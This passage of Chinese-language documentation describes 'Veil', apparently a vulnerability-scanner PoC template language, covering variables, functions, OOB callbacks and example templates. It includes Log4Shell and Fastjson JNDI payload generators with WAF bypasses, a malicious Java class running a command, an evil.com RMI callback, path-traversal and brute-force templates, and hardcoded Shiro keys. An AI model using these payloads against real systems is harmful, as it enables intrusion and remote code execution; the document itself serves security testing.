| `{{null_byte}}` | 字面空字节 `\x00`                                  | `\x00`                                   |
| `{{crlf}}`      | 字面回车换行 `\r\n`                                | `\r\n`                                   |
| `{{oob_domain}}`| OOB 回调域名（OOB 可用时自动填充）                  | `abc123.kvdu84.ceye.io`                  |
| `{{oob_host}}`  | 同 `oob_domain`，完全等效                          | `abc123.kvdu84.ceye.io`                  |
| `{{oob_url}}`   | `http://{{oob_domain}}`                           | `http://abc123.kvdu84.ceye.io`           |
| `{{jndi_addr}}` | 同 `oob_domain`，JNDI 场景别名                    | `abc123.kvdu84.ceye.io`                  |
| `{{shiro_key}}` | **内置列表变量**，自动注入常用 Shiro AES 密钥（硬编码 5 个默认密钥） | `kPH+bIxk5D2deZiIxcaaaA==`（第一个值）   |
| `{{username}}`  | **内置列表变量**，自动从 `wordlists/wp-users.txt` 加载用户名字典 | 文件中第一行的值 |
| `{{password}}`  | **内置列表变量**，自动从 `wordlists/wp-passwords.txt` 加载密码字典 | 文件中第一行的值 |
| `{{email}}`     | **内置列表变量**，自动从 `wordlists/email.txt` 加载邮箱字典 | 文件中第一行的值 |

> **`{{random_token}}`** 每次调用都会生成新的 8 字节随机数据的十六进制编码（16 字符），适合用于唯一标记或探测标识。

> **`{{null_byte}}`** 和 **`{{crlf}}`** 用于构造特殊 payload（如 null byte 注入、CRLF 注入），无需手动输入不可见字符。

> **`{{jndi_addr}}`** 是 `oob_domain` 的别名，专门为 JNDI 注入 payload 设计，使模板语义更清晰。

> **`{{shiro_key}}`** 是内置的列表变量，包含已知的 Apache Shiro 默认 AES 密钥（代码中硬编码了 5 个最常用的密钥）。当模板中引用了 `{{shiro_key}}` 且用户未自行定义同名变量时，引擎会自动注入这些密钥作为多值变量进行迭代。详见[第 11 节](#11-内置-shiro-检测系统)。

> **`{{username}}`、`{{password}}`、`{{email}}`** 是内置的列表变量，从模板文件所在目录**逐级向上**查找 `wordlists/<filename>`；若未找到则回退到当前工作目录的 `veil_poc/wordlists/<filename>`。当模板中引用了这些变量名且用户未自定义同名变量时，引擎会自动注入并按攻击模式迭代。如果对应的字典文件不存在，变量列表为空。

### 8.2 内置函数完整列表

| 函数名                 | 最少参数 | 最多参数 | 说明                                   |
|----------------------|---------|---------|--------------------------------------|
| `base64`             | 1       | 1       | Base64 标准编码（含 `=` 填充）         |
| `base64_decode`      | 1       | 1       | Base64 解码                           |
| `url_encode`         | 1       | 1       | URL 编码（空格变 `+`）                 |
| `url_decode`         | 1       | 1       | URL 解码                              |
| `double_url_encode`  | 1       | 1       | **双重 URL 编码**（WAF 绕过场景）       |
| `md5`                | 1       | 1       | MD5 哈希，32 位小写十六进制            |
| `sha1`               | 1       | 1       | SHA-1 哈希，40 位小写十六进制          |
| `sha256`             | 1       | 1       | SHA-256 哈希，64 位小写十六进制        |
| `hex_encode`         | 1       | 1       | 十六进制编码                          |
| `hex_decode`         | 1       | 1       | 十六进制解码                          |
| `to_lower`           | 1       | 1       | 字符串转小写                          |
| `to_upper`           | 1       | 1       | 字符串转大写                          |
| `trim`               | 1       | 1       | 去除首尾空白字符                      |
| `len`                | 1       | 1       | 返回字符串字节长度                     |
| `reverse`            | 1       | 1       | 按 Unicode rune 反转                  |
| `replace`            | 3       | 3       | 替换所有出现的子串                    |
| `concat`             | 1       | 不限    | 拼接所有参数                          |
| `random_str`         | 0       | 1       | 随机小写字母字符串                    |
| `random_int`         | 0       | 2       | 随机整数                              |
| `aes_cbc`            | 3       | 3       | **AES-CBC 加密**（输入明文 + Base64密钥 + Base64 IV）|
| `aes_cbc_decrypt`    | 3       | 3       | **AES-CBC 解密**                      |
| `shiro_cookie`       | 2       | 2       | **构建 Shiro rememberMe Cookie**      |
| `jndi_payload`       | 1       | 2       | **生成 JNDI LDAP 注入 payload**       |
| `jndi_wrapper`       | 2       | 3       | **生成通用 JNDI 注入 payload**        |
| `jndi_rmi`           | 1       | 2       | **生成 JNDI RMI 注入 payload**        |
| `log4j_payload`      | 1       | 1       | **生成 Log4Shell payload**            |
| `log4j_bypass`       | 1       | 1       | **生成 Log4Shell WAF 绕过 payload**   |
| `fastjson_dnslog`    | 1       | 1       | **生成 Fastjson DNS 检测 payload**    |
| `fastjson_rce`       | 1       | 1       | **生成 Fastjson ≤1.2.24 RCE payload**|
| `fastjson_1247`      | 1       | 1       | **生成 Fastjson ≤1.2.47 绕过 payload**|
| `fastjson_1268`      | 1       | 1       | **生成 Fastjson ≤1.2.68 绕过 payload**|
| `java_class_cmd`     | 1       | 1       | **生成恶意 Java .class 字节码（Base64）**|

### 8.3 每个函数详解

#### 通用编码/哈希函数

##### `base64(x)` — Base64 编码

使用标准编码（含 `=` 填充）。

```poc
Authorization: Basic {{base64(admin:password123)}}
# 结果：YWRtaW46cGFzc3dvcmQxMjM=
```

##### `base64_decode(x)` — Base64 解码

先尝试标准解码（自动补 `==`），失败则尝试无填充解码。

```poc
#$ decoded = {{base64_decode(YWRtaW46cGFzc3dvcmQ=)}}
# 结果：admin:password
```

##### `url_encode(x)` — URL 编码

使用 `url.QueryEscape`：空格变 `+`，特殊字符变 `%XX`。

```poc
GET /search?q={{url_encode(hello world & more)}} HTTP/1.1
# 路径变为：/search?q=hello+world+%26+more
```

##### `url_decode(x)` — URL 解码

```poc
#$ raw = {{url_decode(hello%20world%3D1)}}
# 结果：hello world=1
```

##### `double_url_encode(x)` — 双重 URL 编码

对输入进行两次 URL 编码，常用于 WAF 绕过场景。第一次编码的 `%XX` 再次被编码为 `%25XX`。

```poc
GET /path?param={{double_url_encode(../../../etc/passwd)}} HTTP/1.1
# 第一次编码：..%2F..%2F..%2Fetc%2Fpasswd
# 第二次编码：..%252F..%252F..%252Fetc%252Fpasswd
```

##### `md5(x)` — MD5 哈希

```poc
#$ hash = {{md5(password)}}
# 结果：5f4dcc3b5aa765d61d8327deb882cf99
```

##### `sha1(x)` — SHA-1 哈希

```poc
#$ h = {{sha1(password)}}
# 结果：5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
```

##### `sha256(x)` — SHA-256 哈希

```poc
#$ h = {{sha256(password)}}
# 结果：5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
```

##### `hex_encode(x)` — 十六进制编码

```poc
#$ hex = {{hex_encode(ABC)}}
# 结果：414243
```

##### `hex_decode(x)` — 十六进制解码

```poc
#$ str = {{hex_decode(48656c6c6f)}}
# 结果：Hello
```

##### `to_lower(x)` / `to_upper(x)` — 大小写转换

```poc
#$ low = {{to_lower(ADMIN)}}    # → admin
#$ up = {{to_upper(admin)}}     # → ADMIN
```

##### `trim(x)` — 去除首尾空白

```poc
#$ clean = {{trim(  hello world  )}}
# 结果：hello world
```

##### `len(x)` — 字节长度

```poc
#$ n = {{len(hello)}}
# 结果：5
```

##### `reverse(x)` — 反转字符串

```poc
#$ rev = {{reverse(hello)}}
# 结果：olleh
```

##### `replace(x, old, new)` — 替换所有

```poc
#$ result = {{replace(hello world, world, veil)}}
# 结果：hello veil
```

##### `concat(a, b, ...)` — 字符串拼接

```poc
#$ full_url = {{concat({{Scheme}}://, {{Hostname}}, /api/v1)}}
```

##### `random_str(n)` — 随机小写字母字符串

参数 `n` 可省略，默认 8。字符集：`abcdefghijklmnopqrstuvwxyz`。

```poc
#$ marker = {{random_str(16)}}
X-Trace-Id: {{random_str()}}
```

##### `random_int(min, max)` — 随机整数

参数可省略，默认范围 `[0, 65535)`。返回 `[min, max)` 区间内的随机整数。

```poc
#$ port = {{random_int(10000, 60000)}}
```

#### AES 加解密函数

##### `aes_cbc(plaintext, key_base64, iv_base64)` — AES-CBC 加密

将明文用 AES-CBC 模式加密，返回 Base64 编码的密文。自动进行 PKCS#7 填充。

- `plaintext`：明文字符串
- `key_base64`：AES 密钥的 Base64 编码（16 / 24 / 32 字节）
- `iv_base64`：初始化向量的 Base64 编码（必须 16 字节）

```poc
#$ encrypted = {{aes_cbc(hello world, kPH+bIxk5D2deZiIxcaaaA==, AAAAAAAAAAAAAAAAAAAAAA==)}}
```

##### `aes_cbc_decrypt(ciphertext_base64, key_base64, iv_base64)` — AES-CBC 解密

将 Base64 编码的密文用 AES-CBC 解密，返回明文字符串。自动去除 PKCS#7 填充。

```poc
#$ decrypted = {{aes_cbc_decrypt(xxxxx, kPH+bIxk5D2deZiIxcaaaA==, AAAAAAAAAAAAAAAAAAAAAA==)}}
```

##### `shiro_cookie(key_base64, payload_base64)` — 构建 Shiro rememberMe Cookie

使用给定的 Shiro AES 密钥加密序列化 payload，生成可直接用于 `rememberMe` Cookie 的值。

- 自动生成随机 16 字节 IV
- 输出格式：`Base64(IV + AES-CBC(PKCS7Pad(payload)))`
- 这是 Apache Shiro 框架的标准 rememberMe 加密格式

```poc
#$ cookie_val = {{shiro_cookie({{shiro_key}}, SERIALIZED_PAYLOAD_BASE64)}}
Cookie: rememberMe={{cookie_val}}
```

#### JNDI / Log4j / Fastjson 攻击函数

##### `jndi_payload(addr)` 或 `jndi_payload(addr, path)` — JNDI LDAP 注入

生成标准 JNDI LDAP 注入 payload。

- `addr`：LDAP 服务器地址（通常为 OOB 域名）
- `path`：可选，LDAP 路径，默认为 `a`

```poc
#$ payload = {{jndi_payload({{oob_domain}})}}
# 结果：${jndi:ldap://abc123.kvdu84.ceye.io/a}

#$ payload2 = {{jndi_payload({{oob_domain}}, exploit)}}
# 结果：${jndi:ldap://abc123.kvdu84.ceye.io/exploit}
```

##### `jndi_wrapper(proto, addr, path)` — 通用 JNDI 注入

生成任意协议的 JNDI 注入 payload，支持 ldap、rmi、dns 等。

- `proto`：协议名（ldap、rmi、dns 等）
- `addr`：服务器地址
- `path`：可选，默认为 `a`

```poc
#$ payload = {{jndi_wrapper(ldap, {{oob_domain}}, test)}}
# 结果：${jndi:ldap://abc123.kvdu84.ceye.io/test}

#$ rmi_payload = {{jndi_wrapper(rmi, evil.com:1099, exploit)}}
# 结果：${jndi:rmi://evil.com:1099/exploit}
```

##### `jndi_rmi(addr)` 或 `jndi_rmi(addr, path)` — JNDI RMI 注入

```poc
#$ payload = {{jndi_rmi({{oob_domain}})}}
# 结果：${jndi:rmi://abc123.kvdu84.ceye.io/a}
```

##### `log4j_payload(addr)` — Log4Shell 标准 payload

生成 Log4Shell (CVE-2021-44228) 标准 JNDI 注入。等同于 `jndi_payload`。

```poc
User-Agent: {{log4j_payload({{oob_domain}})}}
# 结果：${jndi:ldap://abc123.kvdu84.ceye.io/a}
```

##### `log4j_bypass(addr)` — Log4Shell WAF 绕过

使用 `${lower:x}` 嵌套语法绕过简单的字符串匹配 WAF。

```poc
User-Agent: {{log4j_bypass({{oob_domain}})}}
# 结果：${${lower:j}ndi:${lower:l}dap://abc123.kvdu84.ceye.io/a}
```

##### `fastjson_dnslog(addr)` — Fastjson DNS 检测

生成 Fastjson autoType DNS 探测 payload（利用 `java.net.Inet4Address`）。

```poc
#$ payload = {{fastjson_dnslog({{oob_domain}})}}
# 结果：{"a":{"@type":"java.net.Inet4Address","val":"abc123.kvdu84.ceye.io"}}
```

##### `fastjson_rce(addr)` — Fastjson ≤1.2.24 RCE payload

生成 Fastjson 1.2.24 及以下版本的 JNDI RCE 利用 payload（`JdbcRowSetImpl`）。

```poc
#$ payload = {{fastjson_rce({{oob_domain}})}}
# 结果：{"a":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://addr/Exploit","autoCommit":true}}
```

##### `fastjson_1247(addr)` — Fastjson ≤1.2.47 绕过 payload

利用 `java.lang.Class` 缓存绕过 autoType 黑名单。

```poc
#$ payload = {{fastjson_1247({{oob_domain}})}}
# 结果：{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://addr/Exploit","autoCommit":true}}
```

##### `fastjson_1268(addr)` — Fastjson ≤1.2.68 绕过 payload

利用 `expectClass` 机制绕过 autoType 检查。

```poc
#$ payload = {{fastjson_1268({{oob_domain}})}}
# 结果：{"@type":"java.lang.AutoCloseable","@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://addr/Exploit","autoCommit":true}
```

##### `java_class_cmd(cmd)` — 恶意 Java .class 字节码

生成一个最小化的 Java .class 文件（Base64 编码），该类在静态初始化块中执行 `Runtime.getRuntime().exec(cmd)`。用于 JNDI + HTTP classloading 场景。

- 类名固定为 `Exploit`
- Java 版本 52.0（Java 8 兼容）
- 包含异常处理，执行失败不会抛出异常

```poc
#$ evil_class = {{java_class_cmd(whoami)}}
# 结果：Base64 编码的 .class 字节码
```

### 8.4 嵌套与迭代解析规则

- 占位符支持**嵌套**：`{{base64({{payload}})}}`
- 解析器对整个字符串最多执行 **8 轮**迭代替换
- 每轮只替换最内层的 `{{...}}`，从内向外逐层展开
- 正则匹配：`\{\{[^{}]+\}\}`

```poc
#$ payload = SELECT 1
#$ encoded = {{base64({{url_encode({{payload}})}})}}
# 第1轮：{{payload}} → SELECT 1
# 第2轮：{{url_encode(SELECT 1)}} → SELECT+1
# 第3轮：{{base64(SELECT+1)}} → U0VMRUNUKzE=
```

**函数参数的解析规则：**

- 参数用逗号 `,` 分隔
- 参数可以用引号包裹（引号会被剥除）
- 不加引号的参数如果是已定义的变量名，会自动解析为变量的值
- 参数中可以包含 `{{...}}` 占位符（会被递归解析）

---

## 9. 多请求链式 PoC

使用 `---`（独占一行）分隔多个请求块。

### 9.1 链式执行规则（默认模式）

- 请求块按顺序执行（Index 0, 1, 2, ...）
- 第 N 个请求块的提取器提取到的变量，从第 N+1 个请求块起可用
- 每个请求块内的 matcher 都必须通过，才继续执行下一块
- **任意一个**请求块 matcher 不通过 → 立即终止，不报告漏洞
- **任意一个**请求块网络错误 → 立即终止
- 所有请求块全部通过 → 判定漏洞存在
- 最终结果的 `MatchedAt` 是最后一个请求的 `FinalURL`

### 9.2 首匹配停止模式（stop_scan）

`#@ stop_scan: true` 是**请求级**指令。当某个请求设置了 `stop_scan: true`，在多值变量迭代过程中，该请求首次匹配成功后会立即停止对该请求的迭代，捕获匹配到的变量值，然后继续执行后续请求链。

接受值：`true`、`1`、`yes` 启用；`false`、`0`、`no` 禁用（与默认行为相同）。

**对比：**

| 行为               | 默认模式                      | `stop_scan: true`              |
|-------------------|------------------------------|-------------------------------|
| 多请求块关系       | 逻辑与（全部通过才算漏洞）     | 逻辑或（任一通过即算漏洞）      |
| 某块不匹配         | 立即终止，判定无漏洞           | 继续尝试下一块                 |
| 典型场景           | 链式利用（登录→提权→读文件）   | 多路径探测（路径A/路径B/路径C）  |

---

## 10. OOB 带外回调系统

### 10.1 工作原理

```
1. veil 启动时自动初始化 OOB 管理器（无需任何参数）
2. 若模板需要 OOB，管理器为每次扫描生成唯一 token（12 位随机字母数字）
3. 注入域名格式：<token>.<provider_base_domain>
4. 发送请求后等待 8 秒，再每 5 秒轮询一次，最多 12 次（总等待约 68 秒）
5. 命中记录 → oob_received = true；超时 → oob_received = false
```

### 10.2 Provider 优先级与自动选择

| 优先级 | Provider             | 类型           | 说明                                      |
|-------|----------------------|----------------|------------------------------------------|
| 1     | **ceye.io**          | DNS + HTTP     | 内置硬编码凭据，最稳定                      |
| 2     | **interactsh**       | DNS + HTTP + SMTP | 公共实例 `oast.pro`，无需注册             |
| 3     | **dnslog.cn**        | DNS            | 中国大陆备用                               |
| 4     | **dig.pm**           | DNS            | 最终备用                                  |

### 10.3 OOB 自动检测逻辑

Runner 会**自动检测**模板是否需要 OOB。检测条件（满足任一即触发）：

- 某个请求块设置了 `#@ oob: dns` 或 `#@ oob: http`
- 某个请求块的 matcher 中含有 `oob_received`
- 请求路径、Body、Header 值中含有 `{{oob_domain}}`、`{{oob_url}}` 或 `{{oob_host}}`
- 任意 `#$` 变量的值中含有上述占位符

### 10.4 在 PoC 中使用 OOB

```poc
GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/test}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

### 10.5 OOB 占位符说明

| 占位符            | 说明                                          |
|-----------------|----------------------------------------------|
| `{{oob_domain}}` | 完整 OOB 回调域名（token + base domain）      |
| `{{oob_host}}`   | 同 `{{oob_domain}}`                          |
| `{{oob_url}}`    | `http://{{oob_domain}}`                      |
| `{{jndi_addr}}`  | 同 `{{oob_domain}}`，JNDI 场景别名            |

### 10.6 OOB 轮询参数（内置，不可在 PoC 中修改）

| 参数         | 值      | 说明                              |
|------------|---------|----------------------------------|
| 初始等待    | 8 秒    | 等待目标服务器完成异步操作          |
| 轮询间隔    | 5 秒    | 每次查询之间的等待时间              |
| 最大轮询次数 | 12 次   | 超过则判定为未收到回调              |
| 总等待上限  | ~68 秒  | 8 + 12×5 = 68 秒                 |

### 10.7 完整 OOB 示例

```poc
## id: CVE-2021-44228
## name: Log4Shell JNDI 注入
## author: hack007x
## severity: critical
## cve: CVE-2021-44228
## tags: log4j,rce,oob,java,jndi

GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/ua}
X-Forwarded-For: ${jndi:ldap://{{oob_domain}}/xff}
X-Api-Version: ${jndi:ldap://{{oob_domain}}/xav}
Referer: ${jndi:ldap://{{oob_domain}}/ref}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

---

## 11. 内置 Shiro 检测系统

Veil 内置了 Apache Shiro 框架的默认 AES 密钥列表（硬编码 5 个最常用密钥），通过 `{{shiro_key}}` 变量自动注入。

### 工作机制

1. **自动检测**：Runner 扫描模板中是否引用了 `{{shiro_key}}`（不区分大小写）
2. **自动注入**：若模板引用了 `{{shiro_key}}` 且用户未自定义同名变量，引擎自动将内置密钥列表注入为多值变量
3. **自动迭代**：按攻击模式（默认 sniper）逐个密钥尝试，任一密钥命中即报告漏洞
4. **可覆盖**：用户可通过 `#$ shiro_key = ...` 自定义密钥列表，覆盖内置列表

### 内置密钥列表（完整）

| 密钥                              | 来源/产品            |
|----------------------------------|---------------------|
| `kPH+bIxk5D2deZiIxcaaaA==`      | Shiro 官方默认       |
| `2AvVhdsgUs0FSA3SDFAdag==`       | 常见默认             |
| `3AvVhmFLUs0KTA3Kprsdag==`       | 常见默认             |
| `4AvVhmFLUs0KTA3Kprsdag==`       | 常见默认             |
| `Z3VucwAAAAAAAAAAAAAAAA==`       | 常见默认             |

> 如需更多密钥，可通过 `#$ shiro_key = key1 | key2 | key3 | ...` 自定义，或使用 `#$ shiro_key = @file(shiro_keys.txt)` 加载外部密钥文件。

### 使用示例

```poc
## id: shiro-default-key-001
## name: Apache Shiro 默认密钥检测
## author: hack007x
## severity: high
## tags: shiro,java,deserialization

GET / HTTP/1.1
Host: {{Hostname}}
Cookie: rememberMe={{shiro_cookie({{shiro_key}}, PAYLOAD_BASE64)}}

#@ matcher: status_code == 200
#@ matcher: header["set-cookie"] not_contains "deleteMe"
```

> `{{shiro_key}}` 作为多值变量，每次迭代会自动替换为列表中的下一个密钥。配合 `{{shiro_cookie()}}` 函数自动完成加密 Cookie 的构建。

---

## 12. 内置 JNDI / Log4j / Fastjson 攻击函数

Veil 内置了针对 Java 生态常见漏洞的专用函数，无需手动构造复杂 payload。

### JNDI 注入系列

| 函数                              | 生成的 payload 格式                                  | 典型漏洞        |
|----------------------------------|-----------------------------------------------------|----------------|
| `{{jndi_payload(addr)}}`         | `${jndi:ldap://addr/a}`                             | 通用 JNDI 注入  |
| `{{jndi_payload(addr, path)}}`   | `${jndi:ldap://addr/path}`                          | 通用 JNDI 注入  |
| `{{jndi_rmi(addr)}}`             | `${jndi:rmi://addr/a}`                              | RMI 反序列化    |
| `{{jndi_wrapper(proto, addr, path)}}` | `${jndi:proto://addr/path}`                    | 任意协议 JNDI   |

### Log4j 系列

| 函数                              | 生成的 payload 格式                                  |
|----------------------------------|------------------------------------------------------|
| `{{log4j_payload(addr)}}`         | `${jndi:ldap://addr/a}`                             |
| `{{log4j_bypass(addr)}}`          | `${${lower:j}ndi:${lower:l}dap://addr/a}`           |

### Fastjson 系列

| 函数                              | 适用版本       | 利用方式                        |
|----------------------------------|---------------|-------------------------------|
| `{{fastjson_dnslog(addr)}}`       | 全版本 DNS 探测 | `Inet4Address` autoType        |
| `{{fastjson_rce(addr)}}`          | ≤ 1.2.24      | `JdbcRowSetImpl` JNDI RCE     |
| `{{fastjson_1247(addr)}}`         | ≤ 1.2.47      | `java.lang.Class` 缓存绕过     |
| `{{fastjson_1268(addr)}}`         | ≤ 1.2.68      | `expectClass` 绕过             |

### 完整示例 — Fastjson 自动探测

```poc
## id: fastjson-detect-001
## name: Fastjson 反序列化检测
## author: hack007x
## severity: critical
## tags: fastjson,java,deserialization,oob

POST /api/json HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{{fastjson_dnslog({{oob_domain}})}}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

---

## 13. 内置 AES 加解密与 Java 反序列化

### AES-CBC 加密/解密

| 函数 | 参数 | 说明 |
|-----|------|-----|
| `aes_cbc(plaintext, key_b64, iv_b64)` | 明文 + Base64 密钥 + Base64 IV | AES-CBC 加密，返回 Base64 密文 |
| `aes_cbc_decrypt(ct_b64, key_b64, iv_b64)` | Base64 密文 + Base64 密钥 + Base64 IV | AES-CBC 解密，返回明文 |

- 自动 PKCS#7 填充/去填充
- 密钥长度支持 16/24/32 字节（AES-128/192/256）
- IV 必须 16 字节

### Shiro rememberMe Cookie

`shiro_cookie(key_b64, payload_b64)` 函数：

1. 解码 Base64 密钥和 payload
2. 生成随机 16 字节 IV
3. PKCS#7 填充 payload
4. AES-CBC 加密
5. 输出 `Base64(IV + ciphertext)`

### Java 恶意 Class 生成

`java_class_cmd(cmd)` 生成一个最小化的 Java .class 文件：

- 类名：`Exploit`
- Java 版本：52.0（Java 8）
- 行为：静态初始化块中执行 `Runtime.getRuntime().exec(cmd)`
- 异常处理：catch Exception 后静默返回
- 输出：Base64 编码的字节码

---

## 14. 注释规则

| 写法               | 效果                         |
|------------------|------------------------------|
| `# 任意文字`       | 整行被忽略                    |
| `#`（单独一行）    | 空注释行，被忽略              |

**以下前缀不是注释：** `## `（元数据）、`#$ `（变量）、`#@ `（指令）、`#> `（提取器）

---

## 15. 解析器行为与边界规则

### 前缀必须有空格

| ❌ 错误写法        | 被解析为 | ✅ 正确写法        |
|-----------------|---------|-----------------| 
| `##name: foo`   | 静默丢弃 | `## name: foo`  |
| `#@matcher: x`  | 静默丢弃 | `#@ matcher: x` |
| `#>extract: x`  | 静默丢弃 | `#> extract: x` |
| `#$var = x`     | 静默丢弃 | `#$ var = x`    |

### 指令出现位置

| 指令类型     | 必须在请求行之后才生效 | 写在请求行之前的结果 |
|------------|----------------------|------------------| 
| `#@ matcher:`    | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `#> extract:`    | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `#@ attack:`     | ❌ 否（模板级指令） | **正常生效**（唯一可在 Pre 区使用的 `#@` 指令）|
| `#@ condition:`  | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `#@ timeout:`    | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `#@ oob:`        | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `#@ stop_scan:`  | ✅ 是              | 被解析器静默忽略；验证器报 **ERROR**   |
| `## `            | 任意位置均生效      | 正常              |
| `#$ `            | 任意位置均生效      | 正常              |

> **关键区别：** `#@ attack:` 是模板级指令，在整个文件任何位置（包括请求行之前）均有效。其他所有 `#@` 指令（`matcher`、`condition`、`follow_redirects`、`timeout`、`oob`、`stop_scan`）都是请求级指令，写在请求行之前会被解析器静默忽略，且被验证器（`-validate`）检测为 ERROR。

### 状态机转换（不可逆）

```
Pre → Headers → Body → Directives
```

### 空行的作用

| 位置           | 遇到空行时的行为                    |
|---------------|-----------------------------------|
| Pre 区        | 忽略                               |
| Headers 区    | 触发 Headers → Body 状态转换       |
| Body 区       | 作为 Body 内容的一部分保留         |
| Directives 区 | 被静默忽略                         |

---

## 16. 内置字典与自动注入系统

Veil 支持**内置列表变量**，当模板中引用了特定变量名（如 `{{username}}`）且用户未自行定义同名变量时，引擎会自动从字典文件加载值并作为多值变量进行迭代。

### 16.1 内置列表变量注册表

| 变量名          | 值来源          | 字典文件                             | 说明                              |
|----------------|----------------|-------------------------------------|----------------------------------|
| `shiro_key`    | 硬编码          | —                                   | 5 个 Shiro 默认 AES 密钥          |
| `username`     | 文件加载        | `wordlists/wp-users.txt`            | 用户名字典                        |
| `password`     | 文件加载        | `wordlists/wp-passwords.txt`        | 密码字典                          |
| `email`        | 文件加载        | `wordlists/email.txt`               | 邮箱字典                          |

### 16.2 字典文件搜索顺序

对于文件加载类型的内置变量，引擎按以下顺序搜索字典文件：

1. 从模板文件所在目录开始，**逐级向上遍历父目录**，每级目录拼接 `wordlists/<filename>` 后查找
2. 当前工作目录下的 `veil_poc/wordlists/<filename>`（最终兜底）

字典文件格式：每行一个值，空行和 `#` 开头的注释行自动跳过。

### 16.3 使用示例

```poc
## id: wp-user-enum-001
## name: WordPress 用户名枚举
## author: hack007x
## severity: medium
## tags: wordpress,enum

GET /wp-json/wp/v2/users?search={{username}} HTTP/1.1
Host: {{Hostname}}

#@ attack: sniper
#@ matcher: status_code == 200
#@ matcher: body contains '"slug"'
#> extract: name=found_user, from=body, json=$.0.slug
```

> 上例中 `{{username}}` 未被 `#$` 定义，引擎自动从 `wordlists/wp-users.txt` 加载用户名列表并逐一迭代。

### 16.4 覆盖规则

用户通过 `#$` 定义的同名变量（无论是单值还是多值）会**覆盖**内置列表变量。例如：

```poc
#$ username = admin | root | testuser
```

此时引擎不会加载 `wp-users.txt`，而是使用用户自定义的三个值。

---

## 17. 完整综合示例

### 示例 1：GET 请求 + 基本匹配

```poc
## id: CVE-2022-22965
## name: Spring Boot Actuator /heapdump 信息泄露
## author: hack007x
## severity: high
## cve: CVE-2022-22965
## tags: spring,actuator,exposure,java
## description: Spring Boot Actuator /heapdump 端点未授权访问
## affects: Spring Boot 2.x with actuator enabled
## cvss-score: 7.5
## verification: true

GET /actuator/heapdump HTTP/1.1
Host: {{Hostname}}
Accept: */*
User-Agent: {{random_ua}}

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "JAVA PROFILE"
#@ matcher: header["content-type"] contains "octet-stream"
```

### 示例 2：POST + JSON Body + 提取器

```poc
## id: user-info-leak-001
## name: 用户接口未授权访问 - 账号信息泄露
## author: hack007x
## severity: high
## tags: api,exposure,idor

POST /api/v1/user/info HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"userId":"1","action":"getInfo"}

#@ matcher: status_code == 200
#@ matcher: body contains '"email"'
#@ matcher: body not_contains "error"
#> extract: name=leaked_email, from=body, regex=/"email"\s*:\s*"([^"]+)"/, group=1
#> extract: name=user_role, from=body, json=$.data.role
```

### 示例 3：OOB 带外检测（Log4Shell）

```poc
## id: CVE-2021-44228
## name: Log4Shell JNDI 注入
## author: hack007x
## severity: critical
## cve: CVE-2021-44228
## tags: log4j,rce,oob,java,jndi
## cvss-score: 10.0

GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: {{log4j_payload({{oob_domain}})}}
X-Forwarded-For: {{log4j_bypass({{oob_domain}})}}
X-Api-Version: {{jndi_payload({{jndi_addr}})}}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

### 示例 4：三步链式请求

```poc
## id: chain-lfi-001
## name: 注册后任意文件读取
## author: hack007x
## severity: critical
## tags: register,lfi,chain

#$ rand_user = {{random_str(8)}}
#$ rand_pass = {{md5({{random_str(12)}})}}

POST /api/register HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}","email":"{{rand_user}}@test.com"}

#@ matcher: status_code == 200
#@ matcher: body contains "success"

---

POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{rand_user}}","password":"{{rand_pass}}"}

#@ matcher: status_code == 200
#@ matcher: body contains "token"
#> extract: name=jwt, from=body, json=$.data.token, internal=true

---

GET /api/file?path=../../../../etc/passwd HTTP/1.1
Host: {{Hostname}}
Authorization: Bearer {{jwt}}

#@ matcher: status_code == 200
#@ matcher: body matches /root:\w+:\d+:\d+/
#> extract: name=passwd_content, from=body, regex=/(root:[^\n]+)/, group=1
```

### 示例 5：版本范围检测

```poc
## id: apache-version-vuln-001
## name: Apache HTTPD 路径穿越版本范围检测
## author: hack007x
## severity: critical
## cve: CVE-2021-41773

GET / HTTP/1.1
Host: {{Hostname}}

#> extract: name=apache_ver, from=headers, regex=/Apache\/([0-9]+\.[0-9]+\.[0-9]+)/, group=1

#@ matcher: status_code == 200
#@ matcher: apache_ver version_ge "2.4.49"
#@ matcher: apache_ver version_lt "2.4.51"
```

### 示例 6：Fastjson 全版本检测（带 OOB）

```poc
## id: fastjson-rce-001
## name: Fastjson 反序列化 RCE
## author: hack007x
## severity: critical
## tags: fastjson,java,rce,oob

POST /api/data HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{{fastjson_dnslog({{oob_domain}})}}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

### 示例 7：弱口令爆破（clusterbomb 模式）

```poc
## id: weak-auth-001
## name: 弱口令爆破
## author: hack007x
## severity: high
## tags: brute,auth

#$ username = admin | root | test | guest
#$ password = 123456 | admin | password | admin123

POST /api/auth HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

username={{username}}&password={{password}}

#@ attack: clusterbomb
#@ matcher: status_code == 200
#@ matcher: body contains "token"
```

### 示例 8：SQL 时间盲注

```poc
## id: sqli-time-blind-001
